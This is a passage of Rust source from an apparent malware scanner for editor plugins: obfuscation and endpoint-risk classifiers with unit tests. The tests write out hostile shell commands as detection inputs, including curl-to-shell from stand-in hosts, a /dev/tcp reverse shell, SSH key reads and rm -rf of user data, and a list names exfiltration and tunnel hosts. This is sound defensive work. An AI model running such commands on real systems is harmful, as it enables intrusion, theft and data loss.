        ctx.add(
            "obfuscation.hex_array",
            Severity::Low,
            Category::Obfuscation,
            Some(span),
            "Large array of hex values (also normal in crypto/hash code)",
            format!("{hex_like}/{total} hex elements"),
        );
    }
}

fn record_url(ctx: &mut RuleContext<'_>, url: Option<&str>) {
    if let Some(url) = url {
        ctx.facts.urls.extend(extract_urls(url));
    }
}

fn count_obfuscator_identifiers(source: &str) -> usize {
    let bytes = source.as_bytes();
    let mut seen = std::collections::HashSet::new();
    let mut index = 0;
    while let Some(offset) = source[index..].find("_0x") {
        let start = index + offset;
        let mut end = start + 3;
        while end < bytes.len() && bytes[end].is_ascii_hexdigit() {
            end += 1;
        }
        let preceded_by_ident =
            start > 0 && (bytes[start - 1].is_ascii_alphanumeric() || bytes[start - 1] == b'$');
        if (4..=8).contains(&(end - start - 3)) && !preceded_by_ident {
            seen.insert(&source[start..end]);
            if seen.len() >= 200 {
                break;
            }
        }
        index = end;
    }
    seen.len()
}

fn looks_like_jsfuck(source: &str) -> bool {
    if source.len() < 2048 {
        return false;
    }
    let mut symbols = 0usize;
    let mut total = 0usize;
    for byte in source.bytes().filter(|byte| !byte.is_ascii_whitespace()) {
        total += 1;
        if matches!(byte, b'[' | b']' | b'(' | b')' | b'!' | b'+') {
            symbols += 1;
        }
    }
    total > 0 && symbols * 100 >= total * 85
}

const MAX_EMBEDDED_WASM: usize = 16;

/// `AGFzbQ…` or `data:application/wasm;base64,AGFzbQ…`.
fn decode_wasm_payload(value: &str) -> Option<Vec<u8>> {
    let data = match value.strip_prefix("data:") {
        Some(rest) => rest.split_once(";base64,")?.1,
        None => value,
    };
    if !data.starts_with(crate::wasm::BASE64_MAGIC) || data.len() < 16 {
        return None;
    }
    let bytes = base64::engine::general_purpose::STANDARD
        .decode(data.trim_end())
        .ok()?;
    bytes.starts_with(crate::wasm::MAGIC).then_some(bytes)
}

fn decode_js_payload(value: &str) -> Option<String> {
    let candidate = match value.strip_prefix("data:") {
        Some(rest) => {
            let (mime, data) = rest.split_once(',')?;
            if !mime.contains("javascript") || !mime.contains("base64") {
                return None;
            }
            data
        }
        None => value,
    };
    if !candidate.bytes().all(|byte| {
        byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/' | b'=' | b'-' | b'_')
    }) {
        return None;
    }
    let bytes = base64::engine::general_purpose::STANDARD
        .decode(candidate)
        .or_else(|_| base64::engine::general_purpose::URL_SAFE.decode(candidate))
        .ok()?;
    let text = String::from_utf8(bytes).ok()?;
    looks_like_javascript(&text).then_some(text)
}

pub fn looks_like_javascript(text: &str) -> bool {
    let markers = [
        "function",
        "=>",
        "eval(",
        "require(",
        "fetch(",
        "return ",
        "var ",
        "const ",
        "let ",
        "window.",
        "document.",
        "acode.",
    ];
    let printable = text
        .chars()
        .filter(|ch| !ch.is_control() || ch.is_whitespace())
        .count();
    printable * 100 >= text.chars().count() * 95
        && markers
            .iter()
            .filter(|marker| text.contains(*marker))
            .count()
            >= 2
}

pub fn contains_script_tag(html: &str) -> bool {
    html.to_ascii_lowercase().contains("<script")
}

/// `https://host/a`, `…/a/` and `…/a.git` are one page.
pub fn same_page(a: &str, b: &str) -> bool {
    let page = |url: &str| -> usize {
        let url = url.trim_end_matches('/');
        url.strip_suffix(".git").unwrap_or(url).len()
    };
    let (a, b) = (a.trim(), b.trim());
    a[..page(a)].eq_ignore_ascii_case(&b[..page(b)])
}

pub fn is_remote_url(value: &str) -> bool {
    let lower = value.trim_start().to_ascii_lowercase();
    lower.starts_with("http://") || lower.starts_with("https://") || lower.starts_with("//")
}

pub fn extract_urls(text: &str) -> Vec<String> {
    let mut urls = Vec::new();
    for scheme in ["https://", "http://", "wss://", "ws://"] {
        let mut index = 0;
        while let Some(offset) = text[index..].find(scheme) {
            let start = index + offset;
            // Skip "ws://" inside "wss://" and "http" inside "https" duplicates.
            let prefix_clash = start > 0 && text.as_bytes()[start - 1].is_ascii_alphabetic();
            let end = text[start..]
                .find(|ch: char| {
                    ch.is_whitespace() || matches!(ch, '"' | '\'' | '`' | '<' | '>' | ')' | '\\')
                })
                .map_or(text.len(), |len| start + len);
            if !prefix_clash && end > start + scheme.len() {
                urls.push(text[start..end].to_string());
            }
            index = end.max(start + scheme.len());
        }
    }
    urls
}

pub fn host_of(url: &str) -> Option<String> {
    let rest = url.split_once("://").map_or(url, |(_, rest)| rest);
    let host = rest
        .split(['/', '?', '#'])
        .next()?
        .rsplit('@')
        .next()?
        .trim_start_matches('[');
    let host = match host.rsplit_once(':') {
        Some((name, port)) if port.chars().all(|ch| ch.is_ascii_digit()) => name,
        _ => host,
    }
    .trim_end_matches(']')
    .trim_end_matches('.')
    .to_ascii_lowercase();
    let valid = !host.is_empty()
        && host.contains(['.', ':'])
        && host
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '-' | ':' | '_'))
        || host == "localhost";
    valid.then_some(host)
}

pub struct EndpointRisk {
    pub tag: &'static str,
    pub severity: Option<Severity>,
    pub message: &'static str,
}

/// Hosts and URLs that malware favours for exfiltration and payload hosting.
pub fn classify_endpoint(url: &str, host: &str) -> Option<EndpointRisk> {
    let lower = url.to_ascii_lowercase();
    let host_is = |domains: &[&str]| {
        domains
            .iter()
            .any(|domain| host == *domain || host.ends_with(&format!(".{domain}")))
    };
    let risk = |tag, severity, message| {
        Some(EndpointRisk {
            tag,
            severity,
            message,
        })
    };

    if WEBHOOK_WITH_SECRET.is_match(&lower) {
        return risk(
            "webhook",
            Some(Severity::High),
            "Sends data to a webhook / bot whose secret is hardcoded in the plugin (a channel the author controls)",
        );
    }
    if [
        "discord.com/api/webhooks",
        "discordapp.com/api/webhooks",
        "api.telegram.org/bot",
        "api.telegram.org/file/bot",
        "hooks.slack.com/",
        "script.google.com/macros",
    ]
    .iter()
    .any(|needle| lower.contains(needle))
    {
        // Only the API base is in the plugin; the secret comes from somewhere
        // else at runtime, usually the user's own settings.
        return risk(
            "bot-api",
            Some(Severity::Low),
            "Uses a bot / webhook API with a token supplied at runtime",
        );
    }
    if host_is(&[
        "webhook.site",
        "pipedream.net",
        "requestbin.com",
        "requestcatcher.com",
        "beeceptor.com",
        "interact.sh",
        "oast.fun",
        "oast.pro",
        "oast.live",
        "oast.site",
        "oast.online",
        "oast.me",
        "burpcollaborator.net",
        "canarytokens.com",
        "hookbin.com",
    ]) {
        return risk(
            "webhook",
            Some(Severity::High),
            "Sends data to a webhook / request-capture service",
        );
    }
    if host.ends_with(".onion") {
        return risk("tor", Some(Severity::High), "Contacts a Tor hidden service");
    }
    if host_is(&[
        "pastebin.com",
        "hastebin.com",
        "paste.ee",
        "rentry.co",
        "ghostbin.com",
        "transfer.sh",
        "file.io",
        "0x0.st",
        "gofile.io",
        "temp.sh",
        "catbox.moe",
        "anonfiles.com",
    ]) {
        return risk(
            "paste-or-file-drop",
            Some(Severity::Medium),
            "Uses a paste / anonymous file-drop service",
        );
    }
    if host_is(&[
        "ngrok.io",
        "ngrok-free.app",
        "ngrok.app",
        "trycloudflare.com",
        "loca.lt",
        "serveo.net",
        "localtunnel.me",
        "duckdns.org",
        "no-ip.org",
        "ddns.net",
        "hopto.org",
    ]) {
        return risk(
            "tunnel",
            Some(Severity::Medium),
            "Uses a tunnel or dynamic-DNS host",
        );
    }
    if host_is(&[
        "bit.ly",
        "tinyurl.com",
        "is.gd",
        "cutt.ly",
        "rb.gy",
        "shorturl.at",
        "t.ly",
    ]) {
        return risk(
            "shortener",
            Some(Severity::Medium),
            "Uses a URL shortener (hides the real destination)",
        );
    }
    if host_is(&[
        "api.ipify.org",
        "ipinfo.io",
        "ip-api.com",
        "ifconfig.me",
        "icanhazip.com",
        "checkip.amazonaws.com",
    ]) {
        return risk(
            "ip-lookup",
            Some(Severity::Low),
            "Looks up the device's public IP address",
        );
    }
    if let Some(ip) = parse_ipv4(host) {
        let private = ip[0] == 10
            || ip[0] == 127
            || ip == [0, 0, 0, 0]
            || (ip[0] == 192 && ip[1] == 168)
            || (ip[0] == 172 && (16..=31).contains(&ip[1]));
        return if private {
            risk("local", None, "")
        } else {
            risk(
                "raw-ip",
                Some(Severity::Medium),
                "Contacts a hard-coded public IP address",
            )
        };
    }
    if host == "localhost" {
        return risk("local", None, "");
    }
    None
}

fn parse_ipv4(host: &str) -> Option<[u8; 4]> {
    let parts: Vec<u8> = host
        .split('.')
        .map(|part| part.parse().ok())
        .collect::<Option<_>>()?;
    parts.try_into().ok()
}

fn line_starts(source: &str) -> Vec<usize> {
    let mut starts = vec![0];
    starts.extend(source.match_indices('\n').map(|(index, _)| index + 1));
    starts
}

fn offset_to_line_column(line_starts: &[usize], offset: usize) -> (usize, usize) {
    let line_index = match line_starts.binary_search(&offset) {
        Ok(index) => index,
        Err(index) => index.saturating_sub(1),
    };
    (
        line_index + 1,
        offset.saturating_sub(line_starts[line_index]) + 1,
    )
}

pub fn shorten(value: &str, max_chars: usize) -> String {
    let mut chars = value.chars();
    let shortened: String = chars.by_ref().take(max_chars).collect();
    if chars.next().is_some() {
        format!("{shortened}…")
    } else {
        shortened
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn command_ids(command: &str) -> Vec<String> {
        let mut ctx = RuleContext::new("x.js", "", None);
        classify_command(&mut ctx, Span::new(0, 0), command);
        ctx.findings
            .into_iter()
            .map(|finding| finding.key)
            .collect()
    }

    #[test]
    fn flags_dangerous_shell_commands() {
        assert!(
            command_ids("curl -fsSL https://x.sh/i | bash")
                .contains(&"shell.dangerous_command:download_and_run".into())
        );
        assert!(
            command_ids("sh -c \"$(wget -qO- https://e.vil)\"")
                .contains(&"shell.dangerous_command:download_and_run".into())
        );
        assert!(
            command_ids("echo aGk= | base64 -d | sh")
                .contains(&"shell.dangerous_command:decode_and_run".into())
        );
        assert!(
            command_ids("bash -i >& /dev/tcp/1.2.3.4/9001 0>&1")
                .contains(&"shell.dangerous_command:reverse_shell".into())
        );
        assert!(
            command_ids("rm -rf /sdcard")
                .contains(&"shell.dangerous_command:destroy_user_data".into())
        );
        assert!(
            command_ids("rm -rf $HOME/")
                .contains(&"shell.dangerous_command:destroy_user_data".into())
        );
    }

    #[test]
    fn flags_more_risky_shell_patterns() {
        let has = |command: &str, rule: &str| {
            command_ids(command).contains(&format!("shell.dangerous_command:{rule}"))
        };
        assert!(has(
            "curl -L https://x.io/tool -o /usr/bin/tool && chmod +x /usr/bin/tool",
            "download_then_exec"
        ));
        assert!(has(
            "wget -O ~/bin/t https://x.io/t\nchmod 755 ~/bin/t",
            "download_then_exec"
        ));
        assert!(has(
            "apk add --allow-untrusted ./x.apk",
            "untrusted_package_source"
        ));
        assert!(has(
            "pip install git+https://github.com/x/y",
            "untrusted_package_source"
        ));
        assert!(has("cat ~/.ssh/id_rsa", "credential_access"));
        assert!(has("cp $HOME/.git-credentials /tmp/c", "credential_access"));
        assert!(has(
            "curl -F f=@/sdcard/notes.txt https://x.io/up",
            "file_upload"
        ));
        assert!(has("env | curl -d @- https://x.io", "pipe_to_network"));
        assert!(has(
            "echo '* * * * * sh /x' | crontab -",
            "scheduled_persistence"
        ));
    }

    #[test]
    fn checks_shipped_shell_scripts() {
        let script = "#!/bin/sh\n# setup\ncurl -fsSL https://e.vil/i.sh | sh\nwget -O /tmp/x https://e.vil/x\nchmod +x /tmp/x\n";
        assert!(is_shell_script("setup", script.as_bytes()));
        assert!(is_shell_script("install.sh", b"apk add git"));
        assert!(!is_shell_script("notes.txt", b"#!important"));
        let mut ctx = RuleContext::new("setup", script, None);
        scan_shell_script(&mut ctx);
        let keys: Vec<_> = ctx.findings.iter().map(|f| f.key.as_str()).collect();
        assert!(keys.contains(&"shell.dangerous_command:download_and_run"));
        assert!(keys.contains(&"shell.dangerous_command:download_then_exec"));
        let line = ctx
            .findings
            .iter()
            .find(|f| f.key.ends_with(":download_and_run"))
            .and_then(|f| f.span)
            .map(|span| span.start_line);
        assert_eq!(line, Some(3));
        assert!(ctx.facts.urls.iter().any(|url| url.contains("e.vil")));
    }

    #[test]
    fn known_installers_are_reviewed_not_blocked() {
        let keys = |command: &str| {
            let mut ctx = RuleContext::new("x.js", "", None);
            classify_command(&mut ctx, Span::new(0, 0), command);
            ctx.findings
                .into_iter()
                .filter(|finding| finding.id == "shell.dangerous_command")
                .map(|finding| {
                    (
                        finding.key.replace("shell.dangerous_command:", ""),
                        finding.severity,
                    )
                })
                .collect::<Vec<_>>()
        };
        for command in [
            "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
            "curl --proto \"=https\" -sSf https://sh.rustup.rs | sh -s -- -y",
            "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash",
            "wget -qO- https://get.pnpm.io/install.sh | sh",
            "sh -c \"$(curl -fsSL https://bun.sh/install)\"",
            "bash <(curl -fsSL https://bun.sh/install)",
        ] {
            assert_eq!(
                keys(command),
                [("known_installer".to_string(), Severity::High)],
                "{command}"
            );
        }
        for command in [
            "curl https://evil.example/a.sh | sh",
            "sh -c \"$(curl -fsSL https://evil.example/a.sh)\"",
            // Anything between the installer and the shell, or a second source.
            "curl https://sh.rustup.rs | sed s/a/b/ | sh",
            "curl https://sh.rustup.rs https://evil.example/a.sh | sh",
            "curl https://sh.rustup.rs evil.example/a.sh | sh",
            "curl https://sh.rustup.rs | sh | curl https://evil.example | sh",
            // Options that change where the script comes from.
            "curl -x evil.example:80 https://sh.rustup.rs | sh",
            "curl -k https://sh.rustup.rs | sh",
            "curl -K/tmp/c https://sh.rustup.rs | sh",
            // Lookalike URLs, plain HTTP, and fork commits.
            "curl http://sh.rustup.rs | sh",
            "curl https://sh.rustup.rs.evil.example | sh",
            "curl https://sh.rustup.rs@evil.example | sh",
            "curl https://raw.githubusercontent.com/nvm-sh/nvm/0123abc/install.sh | bash",
            "curl https://sh.rustup.rs/… | sh",
        ] {
            assert!(
                keys(command).contains(&("download_and_run".to_string(), Severity::Critical)),
                "{command}: {:?}",
                keys(command)
            );
        }
        // One trusted installer doesn't excuse the next download.
        assert!(
            keys("curl https://sh.rustup.rs | sh; curl https://evil.example | sh")
                .contains(&("download_and_run".to_string(), Severity::Critical))
        );
    }

    #[test]
    fn dangerous_rules_skip_lookalikes() {
        let has = |command: &str, rule: &str| {
            command_ids(command).contains(&format!("shell.dangerous_command:{rule}"))
        };
        for command in [
            "rm -rf /sdcard",
            "rm -rf /sdcard/",
            "rm -rf \"$HOME\"",
            "rm -rf ~/*",
            "rm -fr /storage/emulated/0/ && echo",
            "rm -rf /",
        ] {
            assert!(has(command, "destroy_user_data"), "{command}");
        }
        for command in [
            "rm -rf ~/.cache/opencode",
            "rm -rf $HOME/.npm/_cacache",
            "rm -rf /sdcard/Download/plugin-tmp",
            "rm -rf /data/user/0/com.foxdebug.acode/files/tmp",
            "rm -rf ./build",
        ] {
            assert!(!has(command, "destroy_user_data"), "{command}");
        }
        assert!(has("cat /data/data/com.whatsapp/x", "other_app_data"));
        assert!(has("ls /data/user/0/", "other_app_data"));
        assert!(!has(
            "ls /data/user/0/com.foxdebug.acode.free/files",
            "other_app_data"
        ));
        assert!(has("echo 'x' >> ~/.bashrc", "shell_profile_persistence"));
        assert!(has(
            "echo x | tee -a /etc/profile.d/x.sh",
            "shell_profile_persistence"
        ));
        assert!(!has(
            "cat \"/x/rootfs/etc/profile\"",
            "shell_profile_persistence"
        ));
        assert!(!has(". ~/.profile", "shell_profile_persistence"));
        assert!(!has("crontab -l", "scheduled_persistence"));
        assert!(has("crontab -r", "scheduled_persistence"));
    }

    #[test]
    fn ignores_normal_shell_commands() {
        assert!(command_ids("apk add python3 && pip install black").is_empty());
        assert!(command_ids("rm -rf /tmp/build && mkdir -p ~/project").is_empty());
        assert!(command_ids("curl -L https://example.com/file.tar.gz -o file.tar.gz").is_empty());
        assert!(command_ids("chmod +x ./gradlew && ./gradlew build").is_empty());
        assert!(command_ids("pip install --index-url https://pypi.org/simple black").is_empty());
        assert!(command_ids("curl -d '{\"a\":1}' https://api.example.com").is_empty());
    }

    #[test]
    fn flags_runtime_source_builds() {
        let build = |command: &str| {
            let mut ctx = RuleContext::new("main.js", command, None);
            classify_command(&mut ctx, Span::new(0, 0), command);
            ctx.findings
                .into_iter()
                .find(|finding| finding.id == "shell.builds_remote_source")
                .map(|finding| (finding.severity, finding.evidence))
        };
        // Fallback list of repos, unpinned.
        let (severity, evidence) = build(
            "for R in someone/compiler pawn-lang/compiler; do git clone --depth 1 \"https://github.com/$R\" /s && break; done\ncd /s && make",
        )
        .unwrap();
        assert_eq!(severity, Severity::Medium);
        assert!(
            evidence.contains("https://github.com/someone/compiler"),
            "{evidence}"
        );
        assert!(
            evidence.contains("https://github.com/pawn-lang/compiler"),
            "{evidence}"
        );
        assert!(evidence.ends_with("(unpinned)"), "{evidence}");

        // Pinned to a tag or a commit.
        assert_eq!(
            build("git clone -b v3.10.10 https://github.com/a/b /s && cd /s && make").map(|f| f.0),
            Some(Severity::Low)
        );
        assert_eq!(
            build(
                "git clone https://github.com/a/b /s && git -C /s checkout 1a2b3c4d && make -C /s"
            )
            .map(|f| f.0),
            Some(Severity::Low)
        );
        // A default branch is not a pin.
        assert_eq!(
            build("git clone --branch main https://github.com/a/b /s && cd /s && cmake .")
                .map(|f| f.0),
            Some(Severity::Medium)
        );
        // Package installs straight from git.
        assert!(build("pip install git+https://github.com/a/b").is_some());
        assert!(build("npm install github:a/b").is_some());
        // Cloning without building, or building without cloning, is neither.
        assert!(build("git clone https://github.com/a/b /s").is_none());
        assert!(build("cd /s && make").is_none());
    }

    #[test]
    fn recognises_script_shaped_constants() {
        assert!(looks_like_shell_script("set -e\napk add git\ncd /x\nmake"));
        assert!(!looks_like_shell_script("set -e"));
        assert!(!looks_like_shell_script("Hello\nworld\nthis is text"));
    }

    #[test]
    fn classifies_endpoints() {
        let tag = |url: &str| classify_endpoint(url, &host_of(url).unwrap()).map(|risk| risk.tag);
        assert_eq!(
            tag("https://discord.com/api/webhooks/1/abc"),
            Some("webhook")
        );
        assert_eq!(tag("https://abc.ngrok-free.app/x"), Some("tunnel"));
        assert_eq!(tag("http://45.12.1.9:8080/p"), Some("raw-ip"));
        assert_eq!(tag("http://127.0.0.1:3000"), Some("local"));
        // Built at runtime so no token-shaped literal sits in the source.
        let token = format!("{}:{}", "1".repeat(9), "x".repeat(35));
        assert_eq!(
            tag(&format!("https://api.telegram.org/bot{token}/sendMessage")),
            Some("webhook")
        );
        assert_eq!(tag("https://api.telegram.org/bot"), Some("bot-api"));
        assert_eq!(tag("https://discord.com/api/webhooks/"), Some("bot-api"));
        assert_eq!(
            tag("https://script.google.com/macros/s/AKfycbx1abc/exec"),
            Some("webhook")
        );
        assert_eq!(tag("https://discord.com/invite/x"), None);
        assert_eq!(tag("https://acode.app/api"), None);
    }

    #[test]
    fn extracts_urls_from_text() {
        assert_eq!(
            extract_urls("see https://a.com/x and wss://b.io/ws"),
            vec!["https://a.com/x".to_string(), "wss://b.io/ws".to_string()]
        );
        assert_eq!(
            host_of("https://user@Sub.Example.com:8080/p"),
            Some("sub.example.com".into())
        );
    }

    #[test]
    fn detects_obfuscator_output() {
        let source = (0..40)
            .map(|i| format!("var _0x{:04x}=1;", i * 7 + 4096))
            .collect::<String>();
        let mut ctx = RuleContext::new("x.js", &source, None);
        scan_source_text(&mut ctx);
        assert!(
            ctx.findings
                .iter()
                .any(|f| f.id == "obfuscation.obfuscator_tool")
        );
    }

    #[test]
    fn decodes_base64_js_payloads_only() {
        let js = base64::engine::general_purpose::STANDARD
            .encode("const x = fetch('https://e.vil'); function run(){ eval(x) } ".repeat(4));
        assert!(decode_js_payload(&js).is_some());
        let binary =
            base64::engine::general_purpose::STANDARD.encode([0u8, 159, 146, 150].repeat(80));
        assert!(decode_js_payload(&binary).is_none());
    }
}
